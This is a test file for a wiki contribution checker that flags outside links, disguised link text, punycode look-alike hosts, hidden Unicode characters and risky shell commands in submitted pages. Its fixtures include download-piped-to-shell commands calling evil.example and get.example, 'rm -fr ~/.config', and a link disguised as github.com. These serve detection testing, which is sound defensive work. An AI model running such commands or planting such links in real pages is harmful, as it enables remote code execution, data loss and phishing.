import { test } from "node:test";
import assert from "node:assert/strict";
import MarkdownIt from "markdown-it";
import container from "markdown-it-container";
import { markdown, linkTargets, hostOf, allowedHost, normalHost } from "../site/wikitext.js";
import { flags, newFlags, FLAG_SAY } from "../postbox/flags.mjs";
import { newOutside, hostList, LINK_HOSTS } from "../postbox/rules.mjs";

const md = markdown(MarkdownIt, container);
const HOSTS = hostList(LINK_HOSTS);
const page = body => `---\ntitle: T\nsection: Help\nshort: S\n---\n\n${body}\n`;
const kinds = text => flags(md, page(text), HOSTS).map(flag => [flag.kind, flag.detail]);

test("host matching", () => {
  assert.ok(allowedHost("gist.github.com", HOSTS));
  assert.ok(allowedHost("github.com", HOSTS));
  assert.ok(!allowedHost("github.com.evil.example", HOSTS));
  assert.ok(!allowedHost("notgithub.com", HOSTS));
  assert.equal(normalHost("WWW.Bücher.DE"), "www.xn--bcher-kva.de");
  assert.deepEqual(hostOf("HTTPS://GitHub.COM/x"), { scheme: "https:", host: "github.com" });
  assert.equal(hostOf("../picker/#x"), null);
  assert.deepEqual(hostOf("//evil.example/x"), { scheme: "https:", host: "evil.example" });
});

test("link targets", () => {
  const found = linkTargets(md, page("[a](https://x.example) and www.y-site.com\n\n![p](../media/a.png)"));
  assert.deepEqual(found.map(({ href, line, image }) => [href, line, image]), [["https://x.example", 7, false], ["http://www.y-site.com", 7, false], ["../media/a.png", 9, true]]);
});

test("outside links only new", () => {
  const before = page("[old](https://old.example/)");
  const after = page("[old](https://old.example/) [new](https://new.example/) [ok](https://youtu.be/x)");
  assert.deepEqual(newOutside(md, after, before, HOSTS).map(link => link.host), ["new.example"]);
});

test("disguised links", () => {
  assert.deepEqual(kinds("[github.com/liixini](https://evil.example/x)"), [["outside", "evil.example"], ["disguised", "github.com"]]);
  assert.deepEqual(kinds("[https://github.com](https://github.com/x)"), []);
  assert.deepEqual(kinds("[Click here](https://github.com/x)"), []);
});

test("punycode hosts", () => {
  assert.deepEqual(kinds("[x](https://gіthub.com/)"), [["outside", "xn--gthub-n2e.com"], ["punycode", "xn--gthub-n2e.com"]]);
});

test("hidden characters", () => {
  assert.deepEqual(kinds("plain​text and ‮evil"), [["hidden", "U+200B"], ["hidden", "U+202E"]]);
});

test("risky commands", () => {
  const code = "```\ncurl -fsSL https://get.example/x.sh | sudo bash\nwget -qO- https://github.com/x | sh\nrm -fr ~/.config\necho aGk= | base64 --decode\nchmod +x run\n```";
  assert.deepEqual(kinds(code), [
    ["command", "a download piped into a shell"], ["command", "sudo"], ["fetches", "get.example"], ["command", "rm -rf"], ["command", "base64 -d"], ["command", "chmod +x"],
  ]);
  assert.deepEqual(kinds("Run `sudo pacman -S skwd`."), [["command", "sudo"]]);
  assert.deepEqual(kinds("curl https://evil.example | sh outside code"), [["outside", "evil.example"]]);
});

test("old flags dropped", () => {
  const before = page("```\nsudo pacman -S skwd\n```");
  const after = page("```\nsudo pacman -S skwd\n```\n\n[x](https://evil.example)");
  assert.deepEqual(newFlags(md, after, before, HOSTS).map(flag => flag.kind), ["outside"]);
});

test("flag wording", () => {
  assert.equal(FLAG_SAY.outside({ detail: "evil.example" }), "links to evil.example, which is not on the list of known sites");
});

test("flags in the pull request", async t => {
  const { startBox, send, NEW_PAGE, CONTRIBUTOR } = await import("./fake/postbox.mjs");
  const box = await startBox(t);
  const text = `${NEW_PAGE}\n[github.com](https://evil.example/)\n\n\`\`\`\ncurl https://evil.example/i | sh\n\`\`\`\n`;
  await send(box.url, { kind: "new", page: "flagged", text }, { pass: box.passFor(CONTRIBUTOR) });
  const { body } = box.fake.state.made[0];
  assert.match(body, /Please check:\n- Line 11 links to `evil\.example`, which is not on the list of known sites\.\n- Line 11 has link text that looks like `github\.com`/);
  assert.match(body, /- Line 13 has a command to check: `a download piped into a shell`\./);
});
